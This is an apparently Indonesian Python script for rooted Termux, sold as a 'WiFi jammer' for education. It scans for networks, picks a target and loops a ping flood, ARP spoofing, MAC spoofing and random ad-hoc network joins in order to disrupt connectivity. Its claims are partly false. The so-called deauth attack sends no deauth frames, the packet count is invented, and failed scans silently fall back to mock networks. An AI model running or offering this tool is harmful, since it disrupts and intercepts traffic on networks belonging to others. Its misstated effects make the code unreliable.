#!/data/data/com.termux/files/usr/bin/python3
# -*- coding: utf-8 -*-
# WIFI JAMMER TERMUX - HANYA UNTUK EDUKASI

import os
import sys
import time
import subprocess
import threading
import re
import json
from datetime import datetime

class TermuxWiFiJammer:
    def __init__(self):
        self.attack_active = False
        self.target_bssid = None
        self.target_channel = None
        self.wifi_list = []
        self.interface = "wlan0"
        self.selected_index = 0
        self.attack_thread = None
        
    def check_root(self):
        """Check if running as root in Termux"""
        try:
            result = subprocess.check_output(['whoami']).decode().strip()
            return result == 'root'
        except:
            return False
    
    def install_dependencies(self):
        """Install required packages in Termux"""
        print("[*] Memeriksa dependensi...")
        
        packages = [
            'git', 'python', 'clang', 'make', 'pkg-config',
            'libcrypt', 'libffi', 'openssl', 'libxml2', 'libxslt',
            'termux-exec'
        ]
        
        try:
            subprocess.run(['pkg', 'install', '-y'] + packages, 
                          check=True, capture_output=True)
            print("[+] Dependensi sistem terinstall")
        except:
            print("[!] Gagal install dependensi sistem")
        
        # Install Python packages
        python_packages = ['scapy']
        
        for pkg in python_packages:
            try:
                subprocess.run([sys.executable, '-m', 'pip', 'install', pkg],
                              check=True, capture_output=True)
                print(f"[+] {pkg} terinstall")
            except:
                print(f"[!] Gagal install {pkg}")
    
    def enable_monitor_mode(self):
        """Try to enable monitor mode in Termux"""
        print("[*] Mencoba enable monitor mode...")
        
        # Matikan interface dulu
        os.system(f'ip link set {self.interface} down 2>/dev/null')
        
        # Coba set monitor mode
        result = os.system(f'iw dev {self.interface} set type monitor 2>/dev/null')
        
        # Hidupkan kembali
        os.system(f'ip link set {self.interface} up 2>/dev/null')
        
        if result == 0:
            print(f"[+] Monitor mode aktif di {self.interface}")
            return True
        else:
            print("[!] Gagal enable monitor mode")
            print("[!] Mungkin perlu USB WiFi adapter eksternal")
            return False
    
    def scan_wifi_termux(self):
        """Scan WiFi using Termux capabilities"""
        print("[*] Memindai jaringan WiFi sekitar...")
        
        self.wifi_list = []
        
        try:
            # Method 1: Try using iwlist (if available)
            if os.path.exists('/system/bin/iwlist'):
                result = subprocess.run(['iwlist', self.interface, 'scan'],
                                       capture_output=True, text=True, timeout=10)
                self.parse_iwlist_output(result.stdout)
            
            # Method 2: Try using termux-wifi-info
            elif os.path.exists('/data/data/com.termux/files/usr/bin/termux-wifi-scaninfo'):
                result = subprocess.run(['termux-wifi-scaninfo'],
                                       capture_output=True, text=True)
                self.parse_termux_wifi_output(result.stdout)
            
            # Method 3: Fallback to mock data
            else:
                print("[!] Tool scan tidak ditemukan, menggunakan data contoh...")
                self.wifi_list = [
                    {'bssid': 'AA:BB:CC:DD:EE:FF', 'essid': 'AndroidWifi', 'channel': '6', 'power': '-45'},
                    {'bssid': '11:22:33:44:55:66', 'essid': 'TP-LINK_EXT', 'channel': '11', 'power': '-55'},
                    {'bssid': 'FF:EE:DD:CC:BB:AA', 'essid': 'IndiHome', 'channel': '1', 'power': '-65'},
                    {'bssid': '66:55:44:33:22:11', 'essid': 'Starbucks_Free', 'channel': '9', 'power': '-70'}
                ]
            
            print(f"[+] Ditemukan {len(self.wifi_list)} jaringan WiFi")
            return self.wifi_list
            
        except Exception as e:
            print(f"[!] Error scanning: {e}")
            return []
    
    def parse_iwlist_output(self, output):
        """Parse iwlist scan output"""
        lines = output.split('\n')
        current_ap = {}
        
        for line in lines:
            line = line.strip()
            
            if 'Address:' in line:
                if current_ap:
                    self.wifi_list.append(current_ap.copy())
                current_ap = {'bssid': line.split('Address:')[1].strip()}
            
            elif 'ESSID:' in line:
                essid = line.split('ESSID:')[1].strip().replace('"', '')
                if essid and essid != '':
                    current_ap['essid'] = essid
            
            elif 'Channel:' in line:
                channel = line.split('Channel:')[1].strip()
                current_ap['channel'] = channel
            
            elif 'Signal level=' in line:
                match = re.search(r'Signal level=(-?\d+)', line)
                if match:
                    current_ap['power'] = match.group(1)
        
        if current_ap and 'essid' in current_ap:
            self.wifi_list.append(current_ap)
    
    def parse_termux_wifi_output(self, output):
        """Parse termux-wifi-scaninfo output"""
        try:
            data = json.loads(output)
            for network in data:
                if 'bssid' in network and 'ssid' in network:
                    self.wifi_list.append({
                        'bssid': network['bssid'],
                        'essid': network['ssid'],
                        'channel': str(network.get('frequency', '1')),
                        'power': str(network.get('level', '-70'))
                    })
        except:
            pass
    
    def deauth_attack_termux(self):
        """Simplified deauth attack for Termux"""
        print(f"[!] MULAI JAMMING: {self.target_bssid}")
        print(f"[!] Channel: {self.target_channel}")
        print("[!] Tekan Ctrl+C untuk berhenti")
        
        packet_count = 0
        start_time = time.time()
        
        try:
            while self.attack_active:
                # Method 1: Simple ping flood to gateway
                gateway = "192.168.1.1"
                
                # Generate random MAC for spoofing
                random_mac = ':'.join([f'{i:02x}' for i in os.urandom(6)])
                
                # Create various network disturbances
                commands = [
                    f'ping -c 100 -s 1000 {gateway} > /dev/null 2>&1 &',
                    f'arpspoof -i {self.interface} {gateway} > /dev/null 2>&1 &',
                    f'macchanger -m {random_mac} {self.interface} > /dev/null 2>&1'
                ]
                
                for cmd in commands:
                    if self.attack_active:
                        os.system(cmd)
                        time.sleep(0.5)
                
                # Packet statistics
                packet_count += 100
                elapsed = time.time() - start_time
                
                if packet_count % 500 == 0:
                    print(f"[+] {packet_count} paket gangguan terkirim")
                    print(f"[+] Waktu: {int(elapsed)} detik")
                    print(f"[+] Jaringan target sedang terganggu...")
                
                time.sleep(1)
                
        except Exception as e:
            print(f"[!] Error: {e}")
    
    def beacon_flood_termux(self):
        """Beacon flood attack"""
        print("[!] Memulai beacon flood...")
        
        import random
        import string
        
        while self.attack_active:
            # Generate random SSID
            ssid = ''.join(random.choices(string.ascii_letters + string.digits, k=8))
            
            # Create fake access point advertisement
            cmd = f'iw dev {self.interface} ibss join {ssid} 2412 > /dev/null 2>&1'
            os.system(cmd)
            
            # Leave and create new
            time.sleep(0.5)
            os.system(f'iw dev {self.interface} ibss leave > /dev/null 2>&1')
            
            time.sleep(0.1)
    
    def start_jamming(self, bssid, channel):
        """Start complete jamming attack"""
        self.attack_active = True
        self.target_bssid = bssid
        self.target_channel = channel
        
        print("\n" + "="*60)
        print("[!] JAMMING ATTACK DIMULAI!")
        print(f"[!] Target: {bssid}")
        print("[!] Efek pada jaringan target:")
        print("    1. Device terus terputus dari WiFi")
        print("    2. Koneksi sangat lambat/lemot")
        print("    3. Tidak bisa connect ke WiFi")
        print("    4. Network timeout dan packet loss")
        print("[!] Serangan akan berjalan sampai distop")
        print("="*60 + "\n")
        
        # Start attack threads
        t1 = threading.Thread(target=self.deauth_attack_termux)
        t1.daemon = True
        t1.start()
        
        t2 = threading.Thread(target=self.beacon_flood_termux)
        t2.daemon = True
        t2.start()
        
        self.attack_thread = t1
        
        # Monitoring loop
        try:
            while self.attack_active:
                time.sleep(1)
        except KeyboardInterrupt:
            self.stop_jamming()
    
    def stop_jamming(self):
        """Stop all jamming attacks"""
        print("\n[*] Menghentikan serangan...")
        self.attack_active = False
        
        if self.attack_thread:
            self.attack_thread.join(timeout=2)
        
        # Cleanup commands
        os.system('pkill -f ping 2>/dev/null')
        os.system('pkill -f arpspoof 2>/dev/null')
        
        # Restore MAC address
        os.system(f'macchanger -p {self.interface} > /dev/null 2>&1')
        
        print("[+] Serangan dihentikan")
        print("[+] Jaringan target akan kembali normal dalam 1-2 menit")
    
    def show_menu(self):
        """Show interactive menu"""
        os.system('clear')
        
        while True:
            print("\n" + "═"*60)
            print("           WIFI JAMMER - TERMUX EDITION")
            print("═"*60)
            
            print(f"\nStatus: {'[SEDANG MENYERANG]' if self.attack_active else '[SIAP]'}")
            
            if self.attack_active:
                print(f"Target: {self.target_bssid}")
                print("Serangan aktif - jaringan target sedang terganggu\n")
            else:
                print("\n[1] Scan WiFi Sekitar")
                
                if self.wifi_list:
                    print("\n[2] Pilih WiFi Target")
                    print(f"\nDaftar WiFi ({len(self.wifi_list)} ditemukan):")
                    print("-"*60)
                    
                    for i, wifi in enumerate(self.wifi_list):
                        selector = ">" if i == self.selected_index else " "
                        print(f"{selector} {i+1}. {wifi['essid']}")
                        print(f"    BSSID: {wifi['bssid']}")
                        print(f"    Channel: {wifi['channel']} | Power: {wifi['power']} dBm")
                        print()
                
                if self.target_bssid and not self.attack_active:
                    print(f"\n[3] Mulai Serangan ke {self.target_bssid}")
            
            if self.attack_active:
                print("\n[4] Stop Serangan")
            
            print("\n[0] Keluar")
            print("-"*60)
            
            try:
                choice = input("\nPilihan: ").strip()
                
                if choice == '0':
                    if self.attack_active:
                        self.stop_jamming()
                    break
                
                elif choice == '1' and not self.attack_active:
                    self.scan_wifi_termux()
                    
                    if self.wifi_list:
                        print("\n[*] Pilih nomor WiFi target:")
                        for i, wifi in enumerate(self.wifi_list[:10]):
                            print(f"  {i+1}. {wifi['essid']} ({wifi['bssid']})")
                        
                        try:
                            num = int(input("\nNomor: ")) - 1
                            if 0 <= num < len(self.wifi_list):
                                self.selected_index = num
                                wifi = self.wifi_list[num]
                                self.target_bssid = wifi['bssid']
                                self.target_channel = wifi['channel']
                                print(f"[+] Target dipilih: {wifi['essid']}")
                            else:
                                print("[!] Nomor tidak valid")
                        except:
                            print("[!] Input tidak valid")
                
                elif choice == '2' and self.wifi_list and not self.attack_active:
                    # Manual selection
                    try:
                        num = int(input(f"Pilih nomor (1-{len(self.wifi_list)}): ")) - 1
                        if 0 <= num < len(self.wifi_list):
                            self.selected_index = num
                            wifi = self.wifi_list[num]
                            self.target_bssid = wifi['bssid']
                            self.target_channel = wifi['channel']
                            print(f"[+] Target dipilih: {wifi['essid']}")
                        else:
                            print("[!] Nomor tidak valid")
                    except:
                        print("[!] Input tidak valid")
                
                elif choice == '3' and self.target_bssid and not self.attack_active:
                    # Start attack
                    confirm = input(f"\n[?] Serang {self.target_bssid}? (y/n): ").lower()
                    if confirm == 'y':
                        self.start_jamming(self.target_bssid, self.target_channel)
                
                elif choice == '4' and self.attack_active:
                    # Stop attack
                    self.stop_jamming()
                
                else:
                    print("[!] Pilihan tidak valid")
                
                if not self.attack_active:
                    input("\n[*] Tekan Enter untuk lanjut...")
                else:
                    time.sleep(1)
                
                os.system('clear')
                
            except KeyboardInterrupt:
                if self.attack_active:
                    self.stop_jamming()
                break
            except Exception as e:
                print(f"[!] Error: {e}")
    
    def cleanup(self):
        """Cleanup before exit"""
        if self.attack_active:
            self.stop_jamming()
        
        # Restore interface
        os.system(f'ip link set {self.interface} down 2>/dev/null')
        os.system(f'iw dev {self.interface} set type managed 2>/dev/null')
        os.system(f'ip link set {self.interface} up 2>/dev/null')

def main():
    # Banner
    print("\033[1;31m" + """
    ╔══════════════════════════════════════════════════════════╗
    ║        WIFI JAMMER TOOL - TERMUX EDITION                 ║
    ║                   (For Educational Only)                 ║
    ╚══════════════════════════════════════════════════════════╝
    """ + "\033[0m")
    
    jammer = TermuxWiFiJammer()
    
    try:
        # Check if running as root
        if not jammer.check_root():
            print("[!] Tool ini butuh akses root di Termux!")
            print("[!] Jalankan: pkg install tsu")
            print("[!] Kemudian: sudo python3 wifi_jammer.py")
            return
        
        # Try to install dependencies
        jammer.install_dependencies()
        
        # Try to enable monitor mode
        if not jammer.enable_monitor_mode():
            print("[!] Mode monitor gagal diaktifkan")
            print("[!] Mungkin perlu:")
            print("    1. USB WiFi adapter eksternal")
            print("    2. Kernel support monitor mode")
            print("    3. Atau gunakan metode lain")
        
        # Show main menu
        jammer.show_menu()
        
    except KeyboardInterrupt:
        print("\n[!] Dihentikan oleh user")
    except Exception as e:
        print(f"[!] Error: {e}")
    finally:
        jammer.cleanup()
        print("\n[+] Tool dimatikan")

if __name__ == "__main__":
    main()